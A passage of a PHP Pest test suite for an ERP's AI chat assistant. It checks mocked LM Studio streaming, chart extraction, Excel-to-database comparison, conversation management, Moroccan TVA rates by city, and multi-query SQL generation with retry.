    $crudEvents = parseSseOutput($crudRes->streamedContent());
    $synthStage4 = collect($crudEvents)->first(fn ($e) => $e['event'] === 'stage' && ($e['data']['stage'] ?? '') === 'synthesizing');
    $done4 = collect($crudEvents)->firstWhere('event', 'done');

    expect($synthStage4['data']['expect_chart'])->toBeFalse();
    expect($synthStage4['data']['visual_intent'])->toBe('none');
    expect($done4['data']['chart'])->toBeNull();

    // 5. Pure conceptual Dakhla TVA rule question (0 SQL rows, no chart keyword) -> visual_intent: 'none', chart: null
    $sseConcept = buildSseStreamBody([
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => "À Dakhla, la TVA est de 0% (Exonéré).\n\n```chart-spec\n{\"title\":\"Accidental\",\"type\":\"bar\",\"categories\":[\"A\",\"B\"],\"series\":[{\"name\":\"X\",\"data\":[1,2]}]}\n```"]]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
    ]);

    bindMockedLmStudio([
        makeModelsResponse(),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $sseConcept),
    ]);

    $conceptRes = $this->post('/api/ai/chat/stream', [
        'message' => 'Quel est le taux de TVA à Dakhla ?',
        'locale' => 'fr',
    ]);
    $conceptRes->assertStatus(200);
    $conceptEvents = parseSseOutput($conceptRes->streamedContent());
    $synthStage5 = collect($conceptEvents)->first(fn ($e) => $e['event'] === 'stage' && ($e['data']['stage'] ?? '') === 'synthesizing');
    $done5 = collect($conceptEvents)->firstWhere('event', 'done');

    expect($synthStage5['data']['expect_chart'])->toBeFalse();
    expect($synthStage5['data']['visual_intent'])->toBe('none');
    expect($done5['data']['chart'])->toBeNull();
});

test('analyzes Excel spreadsheet statistics, cross-checks against MySQL database, and synthesizes ApexCharts', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    $cat = ChargeCategory::create(['name' => 'Congelé', 'is_allow_negative' => false]);
    $sup = Supplier::create(['name' => 'Atlas Ocean']);
    Charge::create([
        'date' => '2026-11-15',
        'charge_category_id' => $cat->id,
        'supplier_id' => $sup->id,
        'total_price' => 30000.00,
        'total_weight' => 3000.00,
    ]);

    $history = [];
    $sseExcel = buildSseStreamBody([
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['reasoning_content' => 'Comparing Excel totals (30,000 DH) with DB charges (30,000 DH).']]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => 'Excel sum = **30 000.00 DH** (Dakhla 0% TVA), matching live database total **30 000.00 DH** with zero variance.']]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
    ]);

    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson('SELECT s.name AS supplier, COALESCE(SUM(c.total_price), 0) AS total_dh FROM charges c LEFT JOIN suppliers s ON s.id = c.supplier_id WHERE c.deleted_at IS NULL GROUP BY s.id, s.name'),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $sseExcel),
    ], $history);

    $res = $this->post('/api/ai/chat/stream', [
        'message' => 'Compare this Excel spreadsheet against database charges and show chart',
        'locale' => 'en',
        'excel_data' => [
            'filename' => 'dakhla_nov_2026.xlsx',
            'sheetName' => 'Receptions',
            'headers' => ['Supplier', 'Weight_KG', 'Amount_DH'],
            'rows' => [
                ['Supplier' => 'Atlas Ocean', 'Weight_KG' => 1000, 'Amount_DH' => 10000],
                ['Supplier' => 'Atlas Ocean', 'Weight_KG' => 2000, 'Amount_DH' => 20000],
                ['Supplier' => 'Sahara Fish', 'Weight_KG' => null, 'Amount_DH' => 0],
            ],
        ],
    ]);

    $res->assertStatus(200);
    $events = parseSseOutput($res->streamedContent());
    $stages = array_map(fn ($e) => $e['data']['stage'] ?? '', array_values(array_filter($events, fn ($e) => $e['event'] === 'stage')));

    expect($stages)->toContain('analyzing_excel', 'querying', 'synthesizing');

    // Verify server computed stats were injected into LM Studio prompt
    $synthesisReq = json_decode((string) $history[2]['request']->getBody(), true);
    $userPrompt = end($synthesisReq['messages'])['content'];
    expect($userPrompt)->toContain('"sum": 30000');
    expect($userPrompt)->toContain('"median": 10000');
    expect($userPrompt)->toContain('"fill_rate_pct": 66.7');

    // Verify auto-synthesized chart was emitted since multiple rows exist and user asked for chart
    $chartEvent = collect($events)->firstWhere('event', 'chart');
    expect($chartEvent)->not->toBeNull();
    expect($chartEvent['data']['dakhla_zero_tva'])->toBeTrue();

    // Verify Excel filename persisted on user message
    $userMsg = ChatMessage::where('role', 'user')->first();
    expect($userMsg->file_name)->toBe('dakhla_nov_2026.xlsx');
});

test('supports conversation CRUD, export/import, and message reactions/deletion', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    $created = $this->postJson('/api/ai/conversations', ['title' => 'Dakhla Audit'])
        ->assertStatus(201)
        ->json('conversation');

    $convId = $created['id'];

    $msg = ChatMessage::create([
        'user_id' => $admin->id,
        'conversation_id' => $convId,
        'role' => 'agent',
        'text' => 'Net total is 5 000.00 DH (0% TVA).',
        'reasoning' => 'Dakhla tax-exempt analysis',
    ]);

    $this->getJson('/api/ai/conversations')
        ->assertOk()
        ->assertJsonCount(1, 'conversations')
        ->assertJsonPath('conversations.0.id', $convId);

    $this->getJson("/api/ai/conversations/{$convId}/messages")
        ->assertOk()
        ->assertJsonCount(1, 'messages')
        ->assertJsonPath('messages.0.reasoning', 'Dakhla tax-exempt analysis');

    $this->postJson("/api/ai/messages/{$msg->id}/react", ['reaction' => 'like'])
        ->assertOk()
        ->assertJsonPath('reaction', 'like');

    $export = $this->getJson("/api/ai/conversations/{$convId}/export")
        ->assertOk()
        ->json();
    expect($export['messages'])->toHaveCount(1);

    $imported = $this->postJson('/api/ai/conversations/import', [
        'title' => 'Imported Audit',
        'messages' => $export['messages'],
    ])->assertStatus(201)
        ->assertJsonPath('messages_imported', 1)
        ->json('conversation');

    expect($imported['id'])->not->toBe($convId);

    $this->deleteJson("/api/ai/messages/{$msg->id}")->assertOk();
    $this->deleteJson("/api/ai/conversations/{$convId}")->assertOk();
    $this->deleteJson('/api/ai/conversations')->assertOk();
    expect(ChatConversation::forUser($admin->id)->count())->toBe(0);
});

test('verifies live LM Studio LAN API connectivity, Qwen 3.8 reasoning separation, and Dakhla 0% TVA response when reachable', function () {
    $lm = new LMStudioService(null, config('services.lmstudio.url', 'http://192.168.1.160:1234'), config('services.lmstudio.model', 'qwen/qwen4-35b-a3b'));
    $discovery = $lm->listModels();

    if (!$discovery['lmstudio_online']) {
        $this->markTestSkipped('Live LM Studio LAN server at 192.168.1.160:1234 is not reachable from test runner.');
    }

    $discoveredIds = array_column($discovery['models'], 'id');
    expect($discoveredIds)->toContain('qwen/qwen4-35b-a3b');
    expect($discoveredIds)->toContain('qwen/qwen3.8-27b');
    expect($discoveredIds)->not->toContain('text-embedding-nomic-embed-text-v1.5');

    $liveModel = collect($discovery['models'])->firstWhere('is_loaded', true)['id'] ?? $discovery['default_model'];

    $dakhlaPrompt = app(DakhlaAccountingPromptService::class);
    $thinkingDeltas = [];
    $answerDeltas = [];

    $res = $lm->streamChat(
        [
            ['role' => 'system', 'content' => $dakhlaPrompt->getDakhlaAccountingRulesPrompt()],
            ['role' => 'user', 'content' => 'In Dakhla, Morocco, for a client invoice of 10000 DH, what is the TVA rate (%) and final Net amount to pay? Reply concisely in 1 sentence.'],
        ],
        [
            'model' => $liveModel,
            'reasoning_effort' => 'low',
            'max_tokens' => 400,
            'temperature' => 0.1,
        ],
        function (string $delta) use (&$thinkingDeltas) {
            $thinkingDeltas[] = $delta;
        },
        function (string $delta) use (&$answerDeltas) {
            $answerDeltas[] = $delta;
        }
    );

    expect($res['content'])->not->toBe('');
    expect(implode('', $answerDeltas))->toBe($res['content']);
    expect($res['reasoning'])->not->toBe('');
    expect(implode('', $thinkingDeltas))->toBe($res['reasoning']);
    expect($res['content'])->toMatch('/0\s*%|exon|no\s*tva|hors\s*champ/i');
    expect($res['content'])->toMatch('/10[\s,.]?000/');
});

test('adapts Moroccan fiscal localization dynamically across Dakhla (0%), Casablanca (20%), and Laâyoune (0%) in tax service and AI pipeline', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    /** @var MoroccanTaxService $tax */
    $tax = app(MoroccanTaxService::class);

    // 1. Default Dakhla -> 0% TVA (Southern Provinces / Free Zone exemption)
    CompanySetting::setValue('company_origin', 'Dakhla');
    CompanySetting::setValue('company_city', 'Dakhla');
    CompanySetting::setValue('company_tva_regime', 'auto');

    $dakhlaCtx = $tax->getCompanyFiscalContext();
    expect($dakhlaCtx['company_city'])->toBe('Dakhla');
    expect($dakhlaCtx['applies_tva'])->toBeFalse();
    expect($dakhlaCtx['dakhla_zero_tva'])->toBeTrue();
    expect((float) $dakhlaCtx['default_tva_rate'])->toBe(0.0);

    $dakhlaCalc = $tax->calculateTaxForAmount(10000.0, 'sale', 'local');
    expect((float) $dakhlaCalc['tva_rate'])->toBe(0.0);
    expect((float) $dakhlaCalc['total_ttc'])->toBe(10000.0);

    // 2. Switch Company to Casablanca (auto regime -> 20% local TVA, 0% export)
    CompanySetting::setValue('company_origin', 'Casablanca');
    CompanySetting::setValue('company_city', 'Casablanca');
    CompanySetting::setValue('company_tva_regime', 'auto');

    $casaCtx = $tax->getCompanyFiscalContext();
    expect($casaCtx['company_city'])->toBe('Casablanca');
    expect($casaCtx['applies_tva'])->toBeTrue();
    expect($casaCtx['dakhla_zero_tva'])->toBeFalse();
    expect((float) $casaCtx['default_tva_rate'])->toBe(20.0);
    expect($casaCtx['badge_label'])->toContain('Casablanca');
    expect($casaCtx['badge_label'])->toContain('20%');

    $casaLocal = $tax->calculateTaxForAmount(10000.0, 'sale', 'local');
    expect((float) $casaLocal['subtotal_ht'])->toBe(10000.0);
    expect((float) $casaLocal['tva_rate'])->toBe(20.0);
    expect((float) $casaLocal['tva_amount'])->toBe(2000.0);
    expect((float) $casaLocal['total_ttc'])->toBe(12000.0);

    $casaExport = $tax->calculateTaxForAmount(10000.0, 'sale', 'export');
    expect((float) $casaExport['tva_rate'])->toBe(0.0);
    expect((float) $casaExport['total_ttc'])->toBe(10000.0);

    $cat1 = ChargeCategory::create(['name' => 'Logistics', 'is_allow_negative' => false]);
    $cat2 = ChargeCategory::create(['name' => 'Cold Storage', 'is_allow_negative' => false]);
    $sup = Supplier::create(['name' => 'Casa Port Logistics']);
    Charge::create([
        'date' => '2026-11-18',
        'charge_category_id' => $cat1->id,
        'supplier_id' => $sup->id,
        'total_price' => 10000.00,
        'total_weight' => 500.00,
        'tva_rate' => 20.0,
        'tva_amount' => 2000.0,
        'total_ttc' => 12000.0,
    ]);
    Charge::create([
        'date' => '2026-11-19',
        'charge_category_id' => $cat2->id,
        'supplier_id' => $sup->id,
        'total_price' => 5000.00,
        'total_weight' => 250.00,
        'tva_rate' => 20.0,
        'tva_amount' => 1000.0,
        'total_ttc' => 6000.0,
    ]);

    $history = [];
    $sseCasa = buildSseStreamBody([
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => "Casablanca charges: 15 000.00 DH HT + 20% TVA (3 000.00 DH) = 18 000.00 DH TTC.\n\n```chart-spec\n{\"title\":\"Charges Casablanca (HT)\",\"type\":\"bar\",\"categories\":[\"Logistics\",\"Cold Storage\"],\"series\":[{\"name\":\"HT (DH)\",\"data\":[10000,5000]}]}\n```"]]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
    ]);

    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson('SELECT cc.name AS category, SUM(c.total_price) AS total_ht FROM charges c INNER JOIN charge_categories cc ON cc.id = c.charge_category_id WHERE c.deleted_at IS NULL GROUP BY cc.id, cc.name'),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $sseCasa),
    ], $history);

    $casaRes = $this->post('/api/ai/chat/stream', [
        'message' => 'Show me a chart of Casablanca charges with TVA impact',
        'locale' => 'en',
    ]);
    $casaRes->assertStatus(200);
    $casaEvents = parseSseOutput($casaRes->streamedContent());

    $meta = collect($casaEvents)->firstWhere('event', 'meta');
    $synthStage = collect($casaEvents)->first(fn ($e) => $e['event'] === 'stage' && ($e['data']['stage'] ?? '') === 'synthesizing');
    $chartEvent = collect($casaEvents)->firstWhere('event', 'chart');
    $done = collect($casaEvents)->firstWhere('event', 'done');

    expect($meta['data']['company_city'])->toBe('Casablanca');
    expect($meta['data']['applies_tva'])->toBeTrue();
    expect($meta['data']['dakhla_zero_tva'])->toBeFalse();
    expect((float) $meta['data']['default_tva_rate'])->toBe(20.0);

    expect($synthStage['data']['company_city'])->toBe('Casablanca');
    expect($synthStage['data']['label'])->toContain('Casablanca');

    expect($chartEvent['data']['company_city'])->toBe('Casablanca');
    expect($chartEvent['data']['applies_tva'])->toBeTrue();
    expect($chartEvent['data']['dakhla_zero_tva'])->toBeFalse();
    expect($chartEvent['data']['subtitle'])->toContain('Casablanca');

    expect($done['data']['company_city'])->toBe('Casablanca');
    expect($done['data']['applies_tva'])->toBeTrue();
    expect($done['data']['metadata']['dakhla_zero_tva'])->toBeFalse();

    // Verify LM Studio system prompt actively teaches Casablanca 20% TVA
    $synthReq = json_decode((string) $history[2]['request']->getBody(), true);
    $systemPrompt = $synthReq['messages'][0]['content'];
    expect($systemPrompt)->toContain('Casablanca');
    expect($systemPrompt)->toContain('20');

    // 3. Switch Company to Laâyoune (Southern Provinces -> 0% TVA exempt)
    CompanySetting::setValue('company_origin', 'Laâyoune');
    CompanySetting::setValue('company_city', 'Laâyoune');
    CompanySetting::setValue('company_tva_regime', 'auto');

    $laayouneCtx = $tax->getCompanyFiscalContext();
    expect($laayouneCtx['company_city'])->toBe('Laâyoune');
    expect($laayouneCtx['applies_tva'])->toBeFalse();
    expect($laayouneCtx['dakhla_zero_tva'])->toBeTrue();
    expect((float) $laayouneCtx['default_tva_rate'])->toBe(0.0);
});

test('extracts and normalizes heterogeneous multi-chart ApexCharts specs cleanly with zero raw JSON leaks', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    CompanySetting::setValue('company_origin', 'Dakhla');
    CompanySetting::setValue('company_city', 'Dakhla');
    CompanySetting::setValue('company_tva_regime', 'auto');

    $catA = ChargeCategory::create(['name' => 'Congelé', 'is_allow_negative' => false]);
    $catB = ChargeCategory::create(['name' => 'Frais', 'is_allow_negative' => false]);
    $supA = Supplier::create(['name' => 'Dakhla Bay Fisheries']);
    $supB = Supplier::create(['name' => 'Oceanis Sud']);

    Charge::create([
        'date' => '2026-10-10',
        'charge_category_id' => $catA->id,
        'supplier_id' => $supA->id,
        'total_price' => 45000.00,
        'total_weight' => 4500.00,
    ]);
    Charge::create([
        'date' => '2026-11-12',
        'charge_category_id' => $catB->id,
        'supplier_id' => $supB->id,
        'total_price' => 32000.00,
        'total_weight' => 2800.00,
    ]);

    // 1. Multi-block response with 4 heterogeneous chart types (area, donut, horizontalBar, mixed)
    $fourChartsBody = "Executive Dashboard Summary for Dakhla (0% TVA • HT = Net).\n\n"
        . "```chart-spec\n"
        . json_encode([
            'title' => 'Monthly Purchases Trend',
            'type' => 'area',
            'layout' => 'full',
            'unit' => 'DH',
            'value_format' => 'currency',
            'colors' => ['#00897B'],
            'insight' => 'October purchases peaked at 45 000 DH.',
            'categories' => ['2026-10', '2026-11'],
            'series' => [['name' => 'Purchases (DH)', 'data' => [45000, 32000]]],
        ])
        . "\n```\n\n"
        . "```chart-spec\n"
        . json_encode([
            'title' => 'Category Cost Share',
            'type' => 'donut',
            'layout' => 'half',
            'unit' => 'DH',
            'value_format' => 'currency',
            'categories' => ['Congelé', 'Frais'],
            'series' => [45000, 32000],
        ])
        . "\n```\n\n"
        . "```chart-spec\n"
        . json_encode([
            'title' => 'Top Suppliers Ranking',
            'type' => 'horizontalBar',
            'layout' => 'half',
            'unit' => 'DH',
            'show_data_labels' => true,
            'categories' => ['Dakhla Bay Fisheries', 'Oceanis Sud'],
            'series' => [['name' => 'Total DH', 'data' => [45000, 32000]]],
        ])
        . "\n```\n\n"
        . "```chart-spec\n"
        . json_encode([
            'title' => 'Spend vs Weight Efficiency',
            'type' => 'mixed',
            'layout' => 'full',
            'unit' => 'DH',
            'categories' => ['Dakhla Bay Fisheries', 'Oceanis Sud'],
            'series' => [
                ['name' => 'Spend (DH)', 'type' => 'column', 'data' => [45000, 32000]],
                ['name' => 'Weight (KG)', 'type' => 'line', 'data' => [4500, 2800]],
            ],
        ])
        . "\n```";

    // Chunk character-by-character across fence boundaries to stress-test stream filter holdback
    $chunks = [];
    foreach (str_split($fourChartsBody, 29) as $piece) {
        $chunks[] = ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => $piece]]]];
    }
    $chunks[] = ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]];

    $history = [];
    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson('SELECT s.name AS supplier, cc.name AS category, SUM(c.total_price) AS total_dh, SUM(c.total_weight) AS weight_kg FROM charges c INNER JOIN suppliers s ON s.id = c.supplier_id INNER JOIN charge_categories cc ON cc.id = c.charge_category_id WHERE c.deleted_at IS NULL GROUP BY s.id, s.name, cc.id, cc.name'),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], buildSseStreamBody($chunks)),
    ], $history);

    $res = $this->post('/api/ai/chat/stream', [
        'message' => 'Build a 4-chart financial dashboard for purchases trend, category share, supplier ranking, and spend vs weight',
        'locale' => 'en',
    ]);
    $res->assertStatus(200);
    $events = parseSseOutput($res->streamedContent());

    $synthStage = collect($events)->first(fn ($e) => $e['event'] === 'stage' && ($e['data']['stage'] ?? '') === 'synthesizing');
    $chartsEvent = collect($events)->firstWhere('event', 'charts');
    $chartEvent = collect($events)->firstWhere('event', 'chart');
    $done = collect($events)->firstWhere('event', 'done');
    $streamedAnswer = collect($events)->where('event', 'answer')->pluck('data.delta')->implode('');

    expect($synthStage['data']['expected_chart_count'])->toBe(4);
    expect($chartsEvent['data']['charts'])->toHaveCount(4);
    expect(collect($chartsEvent['data']['charts'])->pluck('type')->all())
        ->toBe(['area', 'donut', 'horizontalBar', 'mixed']);

    expect($chartsEvent['data']['charts'][0]['colors'])->toBe(['#00897B']);
    expect($chartsEvent['data']['charts'][0]['insight'])->toBe('October purchases peaked at 45 000 DH.');
    expect($chartsEvent['data']['charts'][2]['horizontal'])->toBeTrue();
    expect($chartsEvent['data']['charts'][2]['show_data_labels'])->toBeTrue();
    expect($chartsEvent['data']['charts'][3]['series'][1]['type'])->toBe('line');

    expect($chartEvent['data']['type'])->toBe('area');
    expect($done['data']['charts'])->toHaveCount(4);
    expect($done['data']['metadata']['charts'])->toHaveCount(4);

    // Ensure ZERO raw chart-spec fences or JSON leaked into streamed SSE answer or persisted answer
    expect($streamedAnswer)->not->toContain('chart-spec');
    expect($streamedAnswer)->not->toContain('"series"');
    expect($done['data']['answer'])->not->toContain('chart-spec');
    expect($done['data']['answer'])->not->toContain('"series"');

    // Verify max_tokens bumped to 8192 for >= 2 charts and system prompt instructs 4 diverse charts
    $synthReq = json_decode((string) $history[2]['request']->getBody(), true);
    expect($synthReq['max_tokens'])->toBe(8192);
    expect($synthReq['messages'][0]['content'])->toContain('4');

    // 2. Also verify {"charts": [...]} wrapper covering radialBar (single value), radar, treemap, and scatter
    $wrappedChartsBody = "Portfolio diagnostics ready.\n\n```json\n"
        . json_encode([
            'charts' => [
                [
                    'title' => 'Collection Rate',
                    'type' => 'radialBar',
                    'unit' => '%',
                    'value_format' => 'percent',
                    'categories' => ['Collected'],
                    'series' => [84.5],
                ],
                [
                    'title' => 'Supplier Risk Radar',
                    'type' => 'radar',
                    'categories' => ['Price', 'Speed', 'Quality', 'Volume', 'Compliance'],
                    'series' => [['name' => 'Dakhla Bay', 'data' => [90, 85, 92, 88, 95]]],
                ],
                [
                    'title' => 'Warehouse Weight Treemap',
                    'type' => 'treemap',
                    'unit' => 'KG',
                    'categories' => ['Congelé', 'Frais'],
                    'series' => [['name' => 'Stock', 'data' => [4500, 2800]]],
                ],
                [
                    'title' => 'Weight vs Price Scatter',
                    'type' => 'scatter',
                    'unit' => 'DH',
                    'series' => [['name' => 'Lots', 'data' => [['x' => 4500, 'y' => 45000], ['x' => 2800, 'y' => 32000]]]],
                ],
            ],
        ])
        . "\n```";

    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson('SELECT s.name AS supplier, SUM(c.total_price) AS total_dh, SUM(c.total_weight) AS weight_kg FROM charges c INNER JOIN suppliers s ON s.id = c.supplier_id WHERE c.deleted_at IS NULL GROUP BY s.id, s.name'),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], buildSseStreamBody([
            ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => $wrappedChartsBody]]]],
            ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
        ])),
    ]);

    $wrapRes = $this->post('/api/ai/chat/stream', [
        'message' => 'Show me 4 diagnostic charts (radial gauge, radar, treemap, scatter)',
        'conversation_id' => $done['data']['conversation_id'],
        'locale' => 'en',
    ]);
    $wrapRes->assertStatus(200);
    $wrapEvents = parseSseOutput($wrapRes->streamedContent());
    $wrapDone = collect($wrapEvents)->firstWhere('event', 'done');
    $wrapStreamed = collect($wrapEvents)->where('event', 'answer')->pluck('data.delta')->implode('');

    expect(collect($wrapDone['data']['charts'])->pluck('type')->all())
        ->toBe(['radialBar', 'radar', 'treemap', 'scatter']);
    expect($wrapDone['data']['charts'][0]['value_format'])->toBe('percent');
    expect($wrapDone['data']['charts'][3]['layout'])->toBe('full');
    expect($wrapDone['data']['charts'][3]['series'][0]['data'][0])->toEqual(['x' => 4500, 'y' => 45000]);
    expect($wrapStreamed)->not->toContain('"charts"');
});

test('decomposes multi-chart requests into independent multi-SQL datasets, injects them into synthesis prompt, and synthesizes fallback multi-charts cleanly', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    $cat1 = ChargeCategory::create(['name' => 'Congelé', 'is_allow_negative' => false]);
    $cat2 = ChargeCategory::create(['name' => 'Frais', 'is_allow_negative' => false]);
    $sup1 = Supplier::create(['name' => 'Dakhla Pelagic']);
    $sup2 = Supplier::create(['name' => 'Sud Marée']);

    Charge::create([
        'date' => '2026-10-05',
        'charge_category_id' => $cat1->id,
        'supplier_id' => $sup1->id,
        'total_price' => 42000.00,
        'total_weight' => 4000.00,
    ]);
    Charge::create([
        'date' => '2026-11-12',
        'charge_category_id' => $cat2->id,
        'supplier_id' => $sup2->id,
        'total_price' => 58000.00,
        'total_weight' => 5200.00,
    ]);
    StaticCharge::create([
        'name_fr' => 'Électricité Frigo',
        'name_en' => 'Cold Storage Power',
        'amount' => 14500.00,
        'date_range_type' => 'ongoing',
        'is_active' => true,
    ]);
    StaticCharge::create([
        'name_fr' => 'Maintenance Compresseur',
        'name_en' => 'Compressor Maintenance',
        'amount' => 6200.00,
        'date_range_type' => 'ongoing',
        'is_active' => true,
    ]);

    $multiSqlJson = json_encode([
        'queries' => [
            [
                'key' => 'monthly_trend',
                'title' => 'Monthly Purchases Trend (DH)',
                'sql' => 'SELECT substr(date, 1, 7) AS month, SUM(total_price) AS total_dh FROM charges WHERE deleted_at IS NULL GROUP BY substr(date, 1, 7) ORDER BY month ASC',
            ],
            [
                'key' => 'category_breakdown',
                'title' => 'Category Cost Share',
                'sql' => 'SELECT cc.name AS category, SUM(c.total_price) AS total_dh FROM charges c INNER JOIN charge_categories cc ON cc.id = c.charge_category_id WHERE c.deleted_at IS NULL GROUP BY cc.id, cc.name',
            ],
            [
                'key' => 'top_suppliers',
                'title' => 'Top Suppliers Spend vs Weight',
                'sql' => 'SELECT s.name AS supplier, SUM(c.total_price) AS total_dh, SUM(c.total_weight) AS total_kg FROM charges c INNER JOIN suppliers s ON s.id = c.supplier_id WHERE c.deleted_at IS NULL GROUP BY s.id, s.name ORDER BY total_dh DESC',
            ],
            [
                'key' => 'fixed_charges',
                'title' => 'Fixed Overhead Breakdown',
                'sql' => 'SELECT name_en AS label, amount AS total_dh FROM static_charges WHERE deleted_at IS NULL AND is_active = 1',
            ],
        ],
    ]);

    // Emits narrative prose WITHOUT fenced chart blocks so autoSynthesizeMultiCharts() emergency fallback triggers cleanly
    $sseNoFences = buildSseStreamBody([
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => 'Multi-query operational summary: total variable charges are 100 000.00 DH plus 20 700.00 DH fixed charges.']]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
    ]);

    $history = [];
    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson("Here is your SQL decomposition:\n```json\n{$multiSqlJson}\n```\nNote: ignores trailing {brace} cleanly."),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $sseNoFences),
    ], $history);

    $res = $this->post('/api/ai/chat/stream', [
        'message' => 'Generate 4 creative different charts analyzing Jupiter ERP charges, categories, suppliers, and fixed overhead',
        'locale' => 'en',
    ]);
    $res->assertStatus(200);
    $events = parseSseOutput($res->streamedContent());

    $sqlEvent = collect($events)->firstWhere('event', 'sql');
    $chartsEvent = collect($events)->firstWhere('event', 'charts');
    $done = collect($events)->firstWhere('event', 'done');

    // Assert multi-SQL execution & combined SQL format
    expect($sqlEvent['data']['datasetCount'])->toBe(4);
    expect($sqlEvent['data']['dataFound'])->toBeTrue();
    expect($sqlEvent['data']['sqlQuery'])->toContain('-- [monthly_trend] Monthly Purchases Trend (DH)');
    expect($sqlEvent['data']['sqlQuery'])->toContain('-- [category_breakdown] Category Cost Share');
    expect($sqlEvent['data']['sqlQuery'])->toContain('-- [top_suppliers] Top Suppliers Spend vs Weight');
    expect($sqlEvent['data']['sqlQuery'])->toContain('-- [fixed_charges] Fixed Overhead Breakdown');

    // Assert focused SQL schema prompt stayed compact (~16 tables instead of full 48-table dump)
    $multiSqlReq = json_decode((string) $history[1]['request']->getBody(), true);
    expect($multiSqlReq['max_tokens'])->toBe(4096);
    expect($multiSqlReq['messages'][0]['content'])->toContain('OUTPUT CONTRACT (SINGLE RAW JSON OBJECT ONLY)');
    expect(substr_count($multiSqlReq['messages'][0]['content'], 'TABLE `'))->toBeLessThanOrEqual(20);

    // Assert synthesis received all 4 named datasets compactly
    $synthReq = json_decode((string) $history[2]['request']->getBody(), true);
    expect($synthReq['max_tokens'])->toBe(8192);
    $synthUserPrompt = end($synthReq['messages'])['content'];
    expect($synthUserPrompt)->toContain('=== MULTI-QUERY MYSQL DATASETS EXECUTED (4) ===');
    expect($synthUserPrompt)->toContain('=== DATASET [monthly_trend]: Monthly Purchases Trend (DH) (2 rows) ===');
    expect($synthUserPrompt)->toContain('=== DATASET [fixed_charges]: Fixed Overhead Breakdown (2 rows) ===');

    // Assert emergency autoSynthesizeMultiCharts() created 4 distinct non-degenerate charts
    expect($chartsEvent['data']['charts'])->toHaveCount(4);
    expect($done['data']['charts'])->toHaveCount(4);
    expect($done['data']['metadata']['charts'])->toHaveCount(4);
    expect(count(array_unique(collect($done['data']['charts'])->pluck('type')->all())))->toBeGreaterThanOrEqual(3);
    expect($done['data']['metadata']['sqlDatasets'])->toHaveCount(4);
});

test('resiliently retries and isolates partial SQL failures in multi-query execution', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    $cat = ChargeCategory::create(['name' => 'Congelé', 'is_allow_negative' => false]);
    $supA = Supplier::create(['name' => 'Atlas Ocean']);
    $supB = Supplier::create(['name' => 'Bahia Cold']);
    Charge::create([
        'date' => '2026-11-01',
        'charge_category_id' => $cat->id,
        'supplier_id' => $supA->id,
        'total_price' => 25000.00,
        'total_weight' => 2500.00,
    ]);
    Charge::create([
        'date' => '2026-11-02',
        'charge_category_id' => $cat->id,
        'supplier_id' => $supB->id,
        'total_price' => 15000.00,
        'total_weight' => 1500.00,
    ]);
    StaticCharge::create([
        'name_fr' => 'Glace',
        'amount' => 3000.00,
        'date_range_type' => 'ongoing',
        'is_active' => true,
    ]);
    StaticCharge::create([
        'name_fr' => 'Eau',
        'amount' => 1800.00,
        'date_range_type' => 'ongoing',
        'is_active' => true,
    ]);

    // 1. One query has a bad column -> auto-repaired via single-SQL retry -> all 3 datasets succeed
    $partialFailJson = json_encode([
        'queries' => [
            [
                'key' => 'suppliers_ok',
                'title' => 'Suppliers Spend',
                'sql' => 'SELECT s.name AS supplier, SUM(c.total_price) AS total_dh FROM charges c INNER JOIN suppliers s ON s.id = c.supplier_id WHERE c.deleted_at IS NULL GROUP BY s.id, s.name',
            ],
            [
                'key' => 'broken_col',
                'title' => 'Daily Charges Breakdown',
                'sql' => 'SELECT nonexistent_col, SUM(total_price) AS total_dh FROM charges WHERE deleted_at IS NULL GROUP BY nonexistent_col',
            ],
            [
                'key' => 'fixed_ok',
                'title' => 'Fixed Overhead',
                'sql' => 'SELECT name_fr AS label, amount AS total_dh FROM static_charges WHERE deleted_at IS NULL',
            ],
        ],
    ]);

    $sseOk = buildSseStreamBody([
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => 'Recovered partial failure cleanly.']]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
    ]);

